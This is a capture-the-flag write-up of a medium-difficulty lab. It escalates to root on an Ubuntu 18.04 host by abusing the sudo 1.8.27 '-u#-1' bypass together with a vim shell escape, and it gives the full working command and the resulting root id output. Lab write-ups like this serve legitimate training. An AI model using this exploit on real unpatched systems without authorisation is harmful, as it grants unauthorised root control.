* **Difficulty**: Medium
* **Categories**: CVE, SUDO
* **Description**: The instance is running a vulnerable version of SUDO (1.8.27), which can be exploited to escalate your privileges.
* **Author**: malwaredetective

Upon logging in, the first thing we take note of is that our target is running an outdated version of Ubuntu.

```bash
$ cat /etc/os-release
NAME="Ubuntu"
VERSION="18.04.6 LTS (Bionic Beaver)"
ID=ubuntu
ID_LIKE=debian
PRETTY_NAME="Ubuntu 18.04.6 LTS"
VERSION_ID="18.04"
HOME_URL="https://www.ubuntu.com/"
SUPPORT_URL="https://help.ubuntu.com/"
BUG_REPORT_URL="https://bugs.launchpad.net/ubuntu/"
PRIVACY_POLICY_URL="https://www.ubuntu.com/legal/terms-and-policies/privacy-policy"
VERSION_CODENAME=bionic
UBUNTU_CODENAME=bionic
```

We start by enumerating our SUDO privileges:

```bash
$ sudo -l
Matching Defaults entries for hacker on root-crawler-level-1:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User hacker may run the following commands on root-crawler-level-1:
    (ALL, !root) NOPASSWD: /usr/bin/vim
```

We discover that we are able to run `/usr/bin/vim`, which is a normally exploitable as a GTFO binary: https://gtfobins.github.io/gtfobins/vim/. However, the inclusion of `!root` within our SUDO configuration prevents us from running SUDO as root.

Since we already identified that our target is running on a legacy OS, we begin enumerating what versions of software we are running. When checking SUDO, we discover with are running sudo version 1.8.27.

```bash
$ sudo -V
Sudo version 1.8.27
Sudoers policy plugin version 1.8.27
Sudoers file grammar version 46
Sudoers I/O plugin version 1.8.27
```

Searching for potential exploits, we discover that this version of SUDO is vulnerable to a potential security bypass that could allow us to escalate our privileges: https://www.exploit-db.com/exploits/47502. By pre-pending our SUDO command with: `-u#-1`, we can manipulate SUDO into executing as the root even user though it's purposely disallowed in our SUDO configuration. 

```bash
sudo -u#-1 vim -c ':!/bin/sh'
```

```bash
# id
uid=0(root) gid=1000(hacker) groups=1000(hacker)
```


